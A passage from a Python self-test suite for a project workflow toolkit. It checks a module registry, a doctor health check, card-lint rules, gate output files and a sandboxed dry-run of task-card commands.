| M-02 | api | the api | src/api/* | M-01 | W-2 | gate | architect | TODO |
""", encoding="utf-8", newline="")
    rc, out = aw(P, "modules")
    check("modules: a valid registry -> MODULES OK modules=2 waves=2", rc == 0 and "MODULES OK modules=2 waves=2" in out, out)
    MF.write_text("""| ID | Module | Purpose | OWNS | Depends | Wave | Gate | Decides | Status |
|---|---|---|---|---|---|---|---|---|
| M-01 | core | x | src/core/* | M-02 | W-1 | g | a | TODO |
| M-02 | api | y | src/api/* | M-01 | W-2 | g | a | TODO |
""", encoding="utf-8", newline="")
    rc, out = aw(P, "modules")
    check("RED: modules catches a dependency cycle / wave order violation", rc == 1 and ("cycle" in out or "same/later wave" in out), out)
    MF.write_text("""| ID | Module | Purpose | OWNS | Depends | Wave | Gate | Decides | Status |
|---|---|---|---|---|---|---|---|---|
| M-01 | core | x | src/* | - | W-1 | g | a | TODO |
| M-02 | dup | y | src/* | - | W-1 | g | a | TODO |
""", encoding="utf-8", newline="")
    rc, out = aw(P, "modules")
    check("RED: modules catches two owners of one file", rc == 1 and "share the glob" in out, out)
    MF.write_text("""| ID | Module | Purpose | OWNS | Depends | Wave | Gate | Decides | Status |
|---|---|---|---|---|---|---|---|---|
| M-01 | core | x | src/* | M-09 | W-1 | g | a | TODO |
""", encoding="utf-8", newline="")
    rc, out = aw(P, "modules")
    check("RED: modules catches an unknown dependency", rc == 1 and "unknown dependency M-09" in out, out)
    MF.write_text("no table here\n", encoding="utf-8", newline="")
    rc, out = aw(P, "modules")
    check("RED: modules without the registry table -> FAIL, exit 1", rc == 1 and "no registry table" in out, out)

    # ---- doctor
    D = new_project(work, "doctor")
    rc, out = aw(D, "doctor")
    check("doctor: a fresh install is healthy (no FAIL line)", rc == 0 and "DOCTOR PASS" in out and "DOCTOR FAIL " not in out, out)
    check("doctor: names the WSL trap and the missing baseline/ratchet", "wsl-bash" in out and "DOCTOR WARN baseline" in out, out)
    (D / "tools/kit.env").write_bytes((D / "tools/kit.env").read_bytes().replace(b"\n", b"\r\n"))
    (D / "tools/gate.sh").write_bytes((D / "tools/gate.sh").read_bytes().replace(b"\n", b"\r\n"))
    rc, out = aw(D, "doctor")
    check("doctor RED: a CRLF .sh -> DOCTOR FAIL line-endings", rc == 1 and "DOCTOR FAIL line-endings" in out, out)
    (D / "tools/kit.env").write_bytes((D / "tools/kit.env").read_bytes().replace(b"\r\n", b"\n"))
    (D / "tools/gate.sh").write_bytes((D / "tools/gate.sh").read_bytes().replace(b"\r\n", b"\n"))
    rc, out = aw(D, "doctor")
    check("doctor: restored kit -> PASS again (doctor never writes)", rc == 0 and "DOCTOR PASS" in out, out)

    # ---- S-194 (P-11, D-150): the argv probe of doctor and the card-lint L62 rule; no default MAX_CALL number anywhere
    code194 = ("import sys, json\nsys.path.insert(0, sys.argv[1])\nimport aw\n"
               "lens = [len(aw._argv_script(n)) for n in aw.ARGV_LADDER]; ends = [aw._argv_script(n).endswith('echo ' + aw.ARGV_SENT) for n in aw.ARGV_LADDER]\n"
               "full = aw._argv_probe(lambda s: aw.ARGV_SENT if aw.ARGV_SENT in s else '')\n"
               "lost = aw._argv_probe(lambda s: aw.ARGV_SENT if len(s) <= 4000 else '')\n"
               "none = aw._argv_probe(lambda s: None)\n"
               "slow = aw._argv_probe(lambda s: aw.ARGV_SENT, budget=-1.0)\n"
               "print(json.dumps([aw.ARGV_LADDER, lens, ends, full, lost, none, slow]))\n")
    rc194, out194 = sh([sys.executable, "-I", "-B", "-c", code194, KIT / "payload/tools"], cwd=work)
    try: lad, lens, ends, full, lost, none, slow = json.loads(out194.strip().splitlines()[-1])
    except (ValueError, IndexError): lad, lens, ends, full, lost, none, slow = [], [], [], [], [], [], []
    check("a194 argv probe ladder: every rung script is exactly its length, ends with the sentinel echo, top rung >= 8200 (P-11)",
          lad == lens and lad != [] and all(ends) and max(lad) >= 8200, out194)
    check("a194 argv probe verdicts: a bash that keeps every tail -> OK max_ok=<top>; one that truncates above 4000 -> WARN naming the exact first lost length 4001 (bisected) and max_ok=4000; a runner that answers nothing -> WARN at the first rung; a spent budget -> WARN",
          full == ["OK", f"max_ok={max(lad)}"] and lost[0] == "WARN" and "sentinel lost at 4001 chars (max_ok=4000)" in lost[1]
          and none[0] == "WARN" and "sentinel lost at 1000 chars (max_ok=0)" in none[1] and slow[0] == "WARN" and "probe over" in slow[1], (full, lost, none, slow))
    ev194 = (D / "tools/kit.env").read_text(encoding="utf-8"); pk194 = (KIT / "payload/tools/kit.env").read_text(encoding="utf-8")
    check("a194 payload kit.env ships `# MAX_CALL=` commented out and no MAX_CALL value anywhere (AGENTS.md rule 1: no default number)",
          "\n# MAX_CALL=\n" in pk194 and not re.search(r"(?m)^\s*MAX_CALL\s*=", pk194) and "1586" not in pk194 and "1586" not in (KIT / "payload/tools/aw.py").read_text(encoding="utf-8")
          and "1586" not in (KIT / "payload/tools/cardlint.py").read_text(encoding="utf-8"), pk194[-400:])
    rc, out = aw(D, "doctor")
    if "DOCTOR OK bash:" in out:
        check("a194 doctor on a fresh install prints the argv probe line (OK max_ok=<n> or WARN naming the lost length)", re.search(r"DOCTOR (OK argv: max_ok=\d+|WARN argv: sentinel lost at \d+ chars)", out) is not None, out)
    else:
        skip("a194 doctor on a fresh install prints the argv probe line", "no bash found by doctor")
    M194 = new_project(work, "maxcall194"); cp194 = M194 / ".hermes/plans/cards/T-050.md"; cp194.parent.mkdir(parents=True, exist_ok=True)
    cp194.write_bytes(LINT_CARD_ROTE.encode("utf-8"))
    rcU, outU = aw(M194, "card-lint", "T-050")
    fl194 = LINT_CARD_ROTE.split("\n").index("```bash") + 1
    body194 = "cat > src/a.py <<'EOF'\nx = 1\nEOF"; n194 = len('cd "' + M194.as_posix() + '" && ') + len(body194)
    def withmax(v):
        kp = M194 / "tools/kit.env"; kp.write_bytes(re.sub(rb"(?m)^MAX_CALL=.*\n?", b"", kp.read_bytes()) + f"MAX_CALL={v}\n".encode()); return aw(M194, "card-lint", "T-050")
    rcO, outO = withmax(n194 - 1); rcE, outE = withmax(n194)
    ne = lambda o: re.search(r"CARD-LINT \w+ errors=(\d+) warn=(\d+)", o).groups()   # the fixture card has floor ERRORs of its own (fresh project): L62 must not change that count
    check("a194 card-lint L62: MAX_CALL unset -> exactly one `LINT INFO L62` line and the same (errors, warn) as with the key at the sent length; set one char below the sent fence -> one ERROR L62 naming the fence line, its length and MAX_CALL, errors + 1; set at the length -> no L62 line",
          outU.count("LINT INFO L62") == 1 and "MAX_CALL unset: run aw.py doctor" in outU and "L62" not in outE and ne(outU) == ne(outE)
          and outO.count("LINT ERROR L62") == 1 and f"LINT ERROR L62 line {fl194}: fence at line {fl194} is {n194} chars as sent" in outO and f"over MAX_CALL={n194 - 1}" in outO
          and int(ne(outO)[0]) == int(ne(outE)[0]) + 1 and ne(outO)[1] == ne(outE)[1], (outU, outO, outE))

    # ---- walk safety: a junction loop must not hang the engine
    J = new_project(work, "junc")
    if os.name == "nt":
        rcj = subprocess.run(["cmd", "/c", "mklink", "/J", str(J / "loop"), str(J)], capture_output=True).returncode
        if rcj == 0:
            try:
                rc, out = aw(J, "start", "T-001", timeout=120)
                check("a junction that points at its own parent does not loop the snapshot", rc == 0 and "START T-001" in out, out)
            except subprocess.TimeoutExpired:
                check("a junction that points at its own parent does not loop the snapshot", False, "timeout")
        else:
            skip("a junction that points at its own parent does not loop the snapshot", "mklink /J unavailable")
    else:
        skip("a junction that points at its own parent does not loop the snapshot", "windows-only check")
    try:
        os.symlink("dangling-target", str(J / "dangling"))
        rc, out = aw(J, "audit")
        check("a dangling symlink does not crash audit", "Traceback" not in out, out)
        (J / "dangling").unlink()
    except (OSError, NotImplementedError) as e:
        skip("a dangling symlink does not crash audit", f"cannot create a symlink here ({type(e).__name__})")

    # ---- gate label is a filename, not a path
    rc, out = aw(P, "gate", "../../evil")
    check("gate: a label with '/' stays inside gate_output/", not (work / "evil.txt").exists() and not (P.parent / "evil.txt").exists(), out)
    rc, out = aw(P, "gate")
    check("gate: no label -> gate_output/gate.txt", rc == 0 and (P / ".hermes/plans/gate_output/gate.txt").is_file(), out)

    # ---- s1-s4: S-90 (PLAN 57) every red gate run keeps a copy in gate_output/fail/ (never beside <name>.txt: flow.py/learn.py glob gate_output/*.txt)
    import hashlib
    FC = new_project(work, "failcopy"); FO = FC / ".hermes/plans/gate_output"; FK = FC / "tools/kit.env"; fke0 = FK.read_text(encoding="utf-8")
    (FC / "tests/red.py").write_text('import sys\nprint("Ran 3 tests")\nsys.exit(1)\n', encoding="utf-8", newline="")
    rcg, outg = aw(FC, "gate", "greenlbl")
    s3a = rcg == 0 and not (FO / "fail").exists()
    FK.write_text(re.sub(r"(?m)^TEST_CMD=.*$", lambda m: f"TEST_CMD={sys.executable} -I -B tests/red.py", fke0), encoding="utf-8", newline="")
    (FO / "fail").mkdir(parents=True, exist_ok=True); t_fc = time.time()   # 62 sentinels occupy every `redlbl.<ts>.txt` name of the next minute: a copy must take `-2`, `-3` and never rewrite them
    for dt in range(-1, 61):
        (FO / "fail" / f"redlbl.{time.strftime('%Y%m%dT%H%M%S', time.localtime(t_fc + dt))}.txt").write_bytes(b"SENTINEL")
    rcr1, outr1 = aw(FC, "gate", "redlbl"); rcr2, outr2 = aw(FC, "gate", "redlbl")
    fcp = sorted((FO / "fail").glob("*.txt"))
    fh0 = {x.name: hashlib.sha256(x.read_bytes()).hexdigest() for x in fcp}
    cps = [x for x in fcp if x.read_bytes().startswith(b"$ ")]
    FK.write_text(fke0, encoding="utf-8", newline="")
    rcg2, outg2 = aw(FC, "gate", "redlbl")
    fcq = sorted((FO / "fail").glob("*.txt"))
    check("s1 S-90 two red gate runs under one label -> exactly 2 new files `redlbl.<ts>-<n>.txt` in gate_output/fail/ (the 62 sentinel names are taken, so `-2` or `-3`), each starting with `$ ` (kills: no copy)",
          rcr1 == 1 and rcr2 == 1 and len(fcp) == 64 and len(cps) == 2 and all(re.fullmatch(r"redlbl\.\d{8}T\d{6}-\d+\.txt", x.name) for x in cps), (rcr1, rcr2, [x.name for x in fcp][-4:], len(fcp), outr1, outr2))
    check("s2 S-90 a green run after the red ones -> exit 0, still 64 files in gate_output/fail/, every one byte-for-byte unchanged, the sentinels too (kills: a copy written through write_utf8 / an existing copy rewritten)",
          rcg2 == 0 and {x.name: hashlib.sha256(x.read_bytes()).hexdigest() for x in fcq} == fh0, (rcg2, len(fcq), outg2))
    check("s3 S-90 a green run under a new label creates no gate_output/fail/ and no copy of its own (kills: a copy or a mkdir on green)",
          s3a and not any(x.name.startswith("greenlbl.") for x in fcq), (rcg, [x.name for x in fcq], outg))
    check("s4 S-90 after the red runs gate_output/*.txt holds exactly greenlbl.txt and redlbl.txt: the copies add no second red file beside <label>.txt (kills: a copy `<label>.FAIL-<ts>.txt` in gate_output/ or through gate_file(label + ...))",
          sorted(x.name for x in FO.glob("*.txt")) == ["greenlbl.txt", "redlbl.txt"], sorted(x.name for x in FO.glob("*.txt")))
    rc, out = aw(P, "nonsense")
    check("unknown command -> exit 2 with a suggestion, no traceback", rc == 2 and "unknown command" in out and "Traceback" not in out, out)

    # ---- v2.0.1 regressions (each one FAILED on 2.0.0; they were found by walking the owner guide, not by the old suite)
    KC = work / "kit_with_pyc"
    shutil.copytree(KIT, KC, ignore=shutil.ignore_patterns(".git", "kit_stage", "__pycache__", ".mypy_cache", ".pytest_cache", ".ruff_cache"))
    (KC / "payload/tools/__pycache__").mkdir(exist_ok=True)
    (KC / "payload/tools/__pycache__/aw.cpython-399.pyc").write_bytes(b"stale")
    (KC / "payload/tools/.mypy_cache").mkdir(exist_ok=True)
    (KC / "payload/tools/.mypy_cache/meta.json").write_bytes(b"{}")
    NP = work / "nopyc"
    rc, out = sh([sys.executable, str(KC / "init_project.py"), str(NP), "--name", "NoPyc"])
    rc2, out2 = sh([sys.executable, str(KC / "init_project.py"), "--check", str(NP)])
    check("install: bytecode lying in the kit is never copied into a project (and --check ignores it)",
          rc == 0 and rc2 == 0 and not any({"__pycache__", ".mypy_cache"} & set(x.parts) or x.suffix == ".pyc" for x in NP.rglob("*")), out + out2)
    cdir = P / ".hermes/plans/cards"
    cdir.mkdir(parents=True, exist_ok=True)
    (cdir / "T-09700.md").write_text("# T-09700 - probe\n", encoding="utf-8", newline="")
    rc, out = aw(P, "next-id", "T")
    check("next-id: a card file on disk (its `# T-NNN` title) is a used id", out.strip() == "T-9701", out)
    (cdir / "T-09700.md").unlink()
    LP = new_project(work, "lintp")
    aw(LP, "ratchet", "--raise", "3", "--i-am-architect")
    lcards = LP / ".hermes/plans/cards"
    lcards.mkdir(parents=True, exist_ok=True)
    (lcards / "T-050.md").write_text(pin61(LINT_CARD_ROTE), encoding="utf-8", newline="")
    (lcards / "SPEC-050.md").write_text(pin61(LINT_CARD_SPEC), encoding="utf-8", newline="")
    rcA, outA = aw(LP, "card-lint", "T-050")
    rcB, outB = aw(LP, "card-lint", "SPEC-050")
    check("card-lint: READY + MEASURED chain + '|' inside a code span + bash-fenced DRY-RUN PROOF lints OK (2.0.0: TypeError, then false L17/L23)",
          rcA == 0 and "CARD-LINT OK errors=0" in outA, outA)
    check("card-lint: a SPEC card without GATE table rows is not judged by L40 (2.0.0: false error)",
          rcB == 0 and "CARD-LINT OK errors=0" in outB, outB)
    (lcards / "T-050.md").write_text(LINT_CARD_ROTE.replace("## INVARIANTS\n", "## INVARIANTS\nas you see fit\n"), encoding="utf-8", newline="")
    rcC, outC = aw(LP, "card-lint", "T-050")
    (lcards / "T-050.md").write_text(LINT_CARD_ROTE.replace("cat > src/a.py", "cat > src/other.py"), encoding="utf-8", newline="")
    rcD, outD = aw(LP, "card-lint", "T-050")
    check("card-lint RED: 'as you see fit' is an ERROR (L21); 2.0.0 unpacked the rule rows in the wrong order and counted none of them",
          rcC == 1 and "LINT ERROR L21" in outC, outC)
    check("card-lint RED: a heredoc in a fenced block that writes outside OWNS is an ERROR (L10); 2.0.0 never read fenced commands",
          rcD == 1 and "LINT ERROR L10" in outD, outD)
    # S-158 L60 (P-35, D-111): a numbered row whose first span pipes without pipefail; the four FIXTURES of .aw/checks.d/vacuous_pipe.py (never imported), then the SPEC lane
    GR = "| 2 | `timeout --signal=KILL 30 bash -o pipefail -c 'python3 -c \"print(1)\" | tail -1'` | `1` |"; assert LINT_CARD_ROTE.count(GR) == 1
    def l60(card, row_old, row_new):
        (lcards / "T-050.md").write_text(card.replace(row_old, row_new), encoding="utf-8", newline=""); return aw(LP, "card-lint", "T-050")
    UG = "| 2 | `timeout --signal=KILL 30 " + "python3 -c \"print(1)\" | tail -1` | `1` |"
    rcE, outE = l60(LINT_CARD_ROTE, GR, UG); kE = ln_of(LINT_CARD_ROTE.replace(GR, UG).split("\n"), "| 2 | `timeout --signal=KILL 30 python3")
    check("RED: card-lint L60 (S-158): the old unguarded piped row in a ROTE card -> exactly one ERROR L60 at that row", rcE == 1 and outE.count("LINT ERROR L60") == 1 and f"LINT ERROR L60 line {kE}: the command pipes" in outE, outE)
    fx = [l60(LINT_CARD_ROTE, GR, r)[1] for r in ("| 2 | `git -C x status --short | wc -l` | `0` |", "| 2 | `a || b` | `0` |", "| 2 | `bash -o pipefail -c 'a | b'` | `0` |", "| 2 | write `x` | - |")]
    (lcards / "SPEC-050.md").write_text(LINT_CARD_SPEC.replace("| 2 | `timeout --signal=KILL 120 python3 -I -B tools/aw.py integrity` |", "| 2 | `timeout --signal=KILL 120 python3 -I -B tools/aw.py integrity | tail -1` |"), encoding="utf-8", newline="")
    rcS, outS = aw(LP, "card-lint", "SPEC-050")
    check("card-lint L60 (S-158): the 4 vacuous_pipe FIXTURES as rows (pipe -> 1 L60; `||`, pipefail, `write` row -> none) and the same pipe row in a SPEC card -> WARN L60, not ERROR",
          [x.count("L60") for x in fx] == [1, 0, 0, 0] and outS.count("LINT WARN L60") == 1 and "LINT ERROR L60" not in outS and rcS == 0, (fx, outS))
    (lcards / "SPEC-050.md").write_text(LINT_CARD_SPEC, encoding="utf-8", newline="")
    # S-167 L61 (P-41, D-117): the DRY-RUN PROOF of a READY card carries `ROWS sha=<dry_sha of the current rows>`
    import re as _re
    def l61(card):
        (lcards / "T-056.md").write_text(card, encoding="utf-8", newline=""); return aw(LP, "card-lint", "T-056")
    c61 = LINT_CARD_ROTE.replace("T-050", "T-056")
    rc0, o0 = l61(c61); rcd, od = aw(LP, "dry-run", "T-056"); m61 = _re.search(r"DRY-RUN T-056 ROWS sha=([0-9a-f]{12}) n=", od)
    okp = c61.rstrip("\n") + "\nDRY-RUN T-056 ROWS sha=" + (m61.group(1) if m61 else "none") + " n=0\n"
    rcA, oA = l61(okp)
    check("card-lint L61 (S-167): a READY ROTE card without `ROWS sha=` in its proof -> ERROR L61 naming the current sha; with the line printed by `aw.py dry-run` -> no L61", m61 is not None and "LINT ERROR L61" in o0 and f"ROWS sha={m61.group(1)}" in o0 and "L61" not in oA, (o0[-300:], od[-200:], oA[-300:]))
    chg = okp.replace("| 2 | `timeout --signal=KILL 30 bash -o pipefail", "| 2 | `timeout --signal=KILL 31 bash -o pipefail", 1); assert chg != okp
    rcB, oB = l61(chg)
    check("RED: card-lint L61 (S-167): one command row byte changed after the dry run -> exactly one ERROR L61", oB.count("LINT ERROR L61") == 1 and rcB == 1, oB[-300:])
    rcC, oC = l61(chg.replace("Status: READY | Lane: ROTE", "Status: TODO | Lane: ROTE", 1))
    check("card-lint L61 (S-167): Status TODO -> no L61", "L61" not in oC, oC[-300:])
    tpl61 = (KIT / "payload/.hermes/plans/TASK_CARD.template.md").read_text(encoding="utf-8")
    check("card-lint L61 (S-167): TASK_CARD.template.md names `aw.py dry-run` and `ROWS sha=`", "aw.py dry-run" in tpl61 and "ROWS sha=" in tpl61)
    (lcards / "T-056.md").unlink(missing_ok=True); (LP / ".hermes/plans/gate_output/T-056.dryrun.txt").unlink(missing_ok=True)
    # S-297 (Q-256): `dry-run` writes the seconds of each row; card-lint L63 refuses a row without reserve under its KILL
    def c63(*rows, status="READY"):
        head = f"# T-057 - seconds probe\n\nStatus: {status} | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none\n\n## STEPS\n| # | Action | Expected |\n|---|---|---|\n"
        return head + "".join(f"| {i} | `{r}` | `ok` |\n" for i, r in enumerate(rows, 1))
    p63 = lcards / "T-057.md"; e63 = LP / ".hermes/plans/gate_output/T-057.dryrun.txt"
    p63.write_text(c63("timeout --signal=KILL 30 bash -c 'sleep 1'", "echo b", "timeout --signal=KILL 30 echo c"), encoding="utf-8", newline="")
    rcS, oS = aw(LP, "dry-run", "T-057"); f63 = e63.read_text(encoding="utf-8").split("\n")
    mS = _re.fullmatch(r"DRY-RUN SECONDS 1=(\d+\.\d) 3=\d+\.\d", f63[-3])
    check("s297-k1 aw.py dry-run: one `DRY-RUN SECONDS k=s` line before the DONE line, the measured seconds of each row that ran, none for a skipped one, nothing of it on stdout",
          rcS == 0 and mS is not None and float(mS.group(1)) >= 1.0 and f63[-2].startswith("DRY-RUN DONE ran=2 skipped=1 ") and "DRY-RUN SECONDS" not in oS, (rcS, oS, f63))
    def l63(row, secs, status="READY", sha=None):
        p63.write_text(c63(row, status=status), encoding="utf-8", newline="")
        sha = sha or __import__("hashlib").sha256(row.encode("utf-8")).hexdigest()[:12]
        e63.write_text(f"DRY-RUN T-057 ROWS sha={sha} n=1\n" + (f"DRY-RUN SECONDS 1={secs}\n" if secs else "") + "DRY-RUN DONE ran=1 skipped=0 nonzero=0\n", encoding="utf-8", newline="")
        return [x for x in aw(LP, "card-lint", "T-057")[1].splitlines() if x.startswith(("LINT ERROR L63", "LINT WARN L63"))]
    R63 = "timeout --signal=KILL 590 python3 x.py"; hit = l63(R63, "524.0")
    one63 = len(hit) == 1 and hit[0].startswith("LINT ERROR L63") and "row took 524.0 s in the dry run under KILL 590, over 3/4" in hit[0]
    check("s297-k2 card-lint L63: 524.0 s of KILL 590 -> one ERROR L63 naming the seconds and the KILL", one63, hit)
    o3 = l63(R63, "403.5"); check("s297-k3 card-lint L63: 403.5 s of KILL 590 -> no L63", one63 and o3 == [], (hit, o3))
    o4 = l63(R63, "442.5"); check("s297-k4 card-lint L63: 442.5 s of KILL 590 (exactly 3/4) -> no L63", one63 and o4 == [], (hit, o4))
    o5 = l63("timeout --signal=KILL 590 bash tools/gate.sh T-057", "524.0")
    check("s297-k5 card-lint L63: 524.0 s on a gate.sh row (one whole suite cannot be split) -> WARN L63, no ERROR", len(o5) == 1 and o5[0].startswith("LINT WARN L63"), o5)
    o6 = l63(R63, "524.0", sha="0" * 12); check("s297-k6 card-lint L63: a dry-run file with another ROWS sha -> no L63", one63 and o6 == [], (hit, o6))
    o7 = l63(R63, ""); check("s297-k7 card-lint L63: a dry-run file without a SECONDS line -> no L63", one63 and o7 == [], (hit, o7))
    o8 = l63(R63, "524.0", status="TODO"); check("s297-k8 card-lint L63: Status TODO -> no L63", one63 and o8 == [], (hit, o8))
    two63 = "timeout --signal=KILL 30 true; timeout --signal=KILL 590 python3 x.py"; o9 = l63(two63, "460.0"); o10 = l63(two63, "470.0")
    check("s297-k9 card-lint L63: the limit of a row with two KILLs is their sum (620): 460.0 s -> no L63, 470.0 s -> one ERROR", o9 == [] and len(o10) == 1, (o9, o10))
    p63.unlink(missing_ok=True); e63.unlink(missing_ok=True)
    # S-166 (P-41 part 1, D-117): aw.py dry-run runs the card's own rows in a scratch copy of the root and writes gate_output/<ID>.dryrun.txt
    DRC = "# T-051 - dry probe\n\n## PRE-FLIGHT\n| # | Command | Expected |\n|---|---|---|\n| 1 | `timeout --signal=KILL 30 bash -c 'echo x > made.txt'` | `ok` |\n| 2 | `echo y > made2.txt` | `ok` |\n| 3 | `timeout --signal=KILL 30 ls $HOME/x` | `ok` |\n\n## STEPS\n```bash\ntimeout --signal=KILL 30 cat <<'EOF'\nbody-hd\nEOF\n```\n\n## ROLLBACK\n`timeout --signal=KILL 30 bash -c 'echo r > rb.txt'`\n"
    def dry(c):
        (lcards / "T-051.md").write_text(c, encoding="utf-8", newline=""); rc_, o_ = aw(LP, "dry-run", "T-051")
        return rc_, o_, (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").read_text(encoding="utf-8").split("\n")
    rc1, o1, f1 = dry(DRC); rc2, o2, f2 = dry(DRC.replace("echo y", "echo z"))
    us = ["timeout --signal=KILL 30 bash -c 'echo x > made.txt'", "echo y > made2.txt", "timeout --signal=KILL 30 ls $HOME/x", "timeout --signal=KILL 30 cat <<'EOF'\nbody-hd\nEOF"]
    sha = __import__("hashlib").sha256("\x00".join(us).encode("utf-8")).hexdigest()[:12]
    check("RED: aw.py dry-run (S-166): a PRE-FLIGHT row with a timeout `echo x > made.txt` runs in the copy (`ROW 1 PRE-FLIGHT:` ... `rc=0`), the real tree gets no made.txt; line 1 = `ROWS sha=<sha256 of the 4 units joined by NUL, 12 hex> n=4`, last = `ran=2 skipped=2 nonzero=0`",
          rc1 == 0 and not (LP / "made.txt").exists() and f1[0] == f"DRY-RUN T-051 ROWS sha={sha} n=4" and any(x.startswith("ROW 1 PRE-FLIGHT:") and x.endswith(" rc=0") for x in f1) and f1[-2] == "DRY-RUN DONE ran=2 skipped=2 nonzero=0", (rc1, o1, f1))
    check("aw.py dry-run (S-166): a row without timeout -> `SKIP no-timeout`, a row naming $HOME -> `SKIP abs-path`, neither is run (no made2.txt)",
          any(x.startswith("ROW 2 ") and x.endswith(" SKIP no-timeout") for x in f1) and any(x.startswith("ROW 3 ") and x.endswith(" SKIP abs-path") for x in f1) and not (LP / "made2.txt").exists(), f1)
    check("aw.py dry-run (S-166): a ROLLBACK backtick command is neither run nor listed; a fenced bash block with a heredoc is ONE unit (`ROW 4 STEPS:`) whose body is its output (`    body-hd`)",
          not (LP / "rb.txt").exists() and not any("rb.txt" in x for x in f1) and any(x.startswith("ROW 4 STEPS:") and x.endswith(" rc=0") for x in f1) and "    body-hd" in f1, f1)
    check("aw.py dry-run (S-166): changing one byte of one row changes the ROWS sha of line 1; stdout shows the first and the last line of the file",
          rc2 == 0 and f2[0] != f1[0] and f2[0].startswith("DRY-RUN T-051 ROWS sha=") and f1[0] in o1 and f1[-2] in o1, (f1[0], f2[0], o1))
    (lcards / "T-051.md").unlink(missing_ok=True); (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").unlink(missing_ok=True)
    # S-169 (AUD-166): the dry-run scratch copy is removed even when the tree holds a read-only file (Windows rmtree skips those)
    ro = LP / "ro-s169.txt"; ro.write_text("x", encoding="utf-8"); os.chmod(ro, 0o444)
    tdir = Path(tempfile.gettempdir()); before = set(tdir.glob("aw_dryrun_*"))
    (lcards / "T-051.md").write_text("# T-051 - ro probe\n\n## PRE-FLIGHT\n| # | Command | Expected |\n|---|---|---|\n| 1 | `timeout --signal=KILL 30 bash -c 'echo x > made.txt'` | `ok` |\n", encoding="utf-8", newline="")
    rc3, o3 = aw(LP, "dry-run", "T-051"); left = set(tdir.glob("aw_dryrun_*")) - before
    check("aw.py dry-run removes its scratch copy although the tree holds a read-only file, no `DRY-RUN WARN` (S-169)", rc3 == 0 and not left and "DRY-RUN WARN" not in o3, (rc3, o3, sorted(left)))
    os.chmod(ro, 0o666); ro.unlink(); (lcards / "T-051.md").unlink(missing_ok=True); (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").unlink(missing_ok=True)
    # S-174 (AUD-171, AUD-170): cleanup never aborts at the first undeletable entry and says what is left; stale dirs of earlier runs are listed
    import contextlib, importlib.util, io
    sp174 = importlib.util.spec_from_file_location("cardlint_s174", KIT / "payload/tools/cardlint.py"); m174 = importlib.util.module_from_spec(sp174); sp174.loader.exec_module(m174)
    if os.name == "nt":
        d174 = Path(tempfile.mkdtemp(prefix="aw_selftest_rm_")); (d174 / "a/deep").mkdir(parents=True); (d174 / "z_free.txt").write_text("x", encoding="utf-8")
        fh174 = open(d174 / "a/deep/held.txt", "w"); res1 = m174._rm_tree(d174); free_gone = not (d174 / "z_free.txt").exists(); fh174.close(); res2 = m174._rm_tree(d174)
        check("t1 (S-174) _rm_tree keeps going past an entry it cannot remove (an open handle), returns it, and a second call after the handle is closed returns [] and removes the dir",
              any(str(x).endswith("held.txt") for x in res1 or []) and free_gone and res2 == [] and not d174.exists(), (res1, free_gone, res2))
        shutil.rmtree(d174, ignore_errors=True)
    else:
        skip("t1 (S-174) _rm_tree past an undeletable entry", "an open handle does not block unlink on POSIX")
    c174 = lcards / "T-051.md"; c174.write_text("# T-051 - leftover probe\n\n## PRE-FLIGHT\n| # | Command | Expected |\n|---|---|---|\n| 1 | `timeout --signal=KILL 30 bash -c 'echo x > made.txt'` | `ok` |\n", encoding="utf-8", newline="")
    m174._rm_tree = lambda p: ["fake-left-entry"]; buf174 = io.StringIO()
    with contextlib.redirect_stdout(buf174): rc174 = m174.dry_run(c174, LP)
    ev174 = (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").read_text(encoding="utf-8").split("\n"); li174 = [i for i, x in enumerate(ev174) if x.startswith("DRY-RUN LEFT ")]
    for x in ev174:
        if x.startswith("DRY-RUN LEFT "): shutil.rmtree(x[len("DRY-RUN LEFT "):x.rindex(" entries=")], ignore_errors=True)
    check("t2 (S-174) a scratch copy that stays: rc 3, evidence `DRY-RUN LEFT <dir> entries=1` just before the DONE line, line 1 still `DRY-RUN T-051 ROWS sha=`, stdout shows the LEFT line between the first and the last line",
          rc174 == 3 and len(li174) == 1 and ev174[li174[0] + 1] == "    fake-left-entry" and ev174[-2].startswith("DRY-RUN DONE ") and ev174[0].startswith("DRY-RUN T-051 ROWS sha=")
          and buf174.getvalue().splitlines()[0] == ev174[0] and any(x.startswith("DRY-RUN LEFT ") for x in buf174.getvalue().splitlines()[1:-1]), (rc174, ev174, buf174.getvalue()))
    (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").unlink(missing_ok=True)
    stale174 = Path(tempfile.gettempdir()) / f"aw_dryrun_selftest_stale_{os.getpid()}"; stale174.mkdir()
    rc175, o175 = aw(LP, "dry-run", "T-051"); ev175 = (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").read_text(encoding="utf-8").split("\n"); stale174.rmdir()
    check("t3 (S-174) stale `aw_dryrun_*` dirs of earlier runs are listed in the evidence directly after line 1 (`DRY-RUN STALE n=`) and nothing is deleted; stdout still starts with line 1",
          rc175 == 0 and ev175[0].startswith("DRY-RUN T-051 ROWS sha=") and ev175[1].startswith("DRY-RUN STALE n=") and ("    " + stale174.name) in ev175 and o175.splitlines()[0] == ev175[0], (rc175, ev175[:4], o175))
    c174.unlink(missing_ok=True); (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").unlink(missing_ok=True); (LP / "made.txt").unlink(missing_ok=True)
    # S-187 (AUD-179, AUD-41): the dry-run scratch copy skips SKIP_DIRS names except .git (rows read .git); a bare cardlint.dry_run copies everything
    gd187 = LP / ".git"; had_git187 = gd187.exists(); gd187.mkdir(exist_ok=True)
    for rel187 in (".git/s187.txt", "graphify-out/s187.txt", "rtk/s187.txt", ".hermes/plans/backups/s187.txt"): (LP / rel187).parent.mkdir(parents=True, exist_ok=True); (LP / rel187).write_text("x\n", encoding="utf-8", newline="")
    ROW187 = "timeout --signal=KILL 30 bash -c 'for f in .git graphify-out rtk .hermes/plans/backups; do test -f $f/s187.txt && echo HAS-$f || echo NO-$f; done'"
    c187 = lcards / "T-051.md"; c187.write_text("# T-051 - skip probe\n\n## PRE-FLIGHT\n| # | Command | Expected |\n|---|---|---|\n| 1 | `" + ROW187 + "` | `ok` |\n", encoding="utf-8", newline="")
    rc187, o187 = aw(LP, "dry-run", "T-051"); ev187 = (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").read_text(encoding="utf-8").split("\n")
    buf187 = io.StringIO()
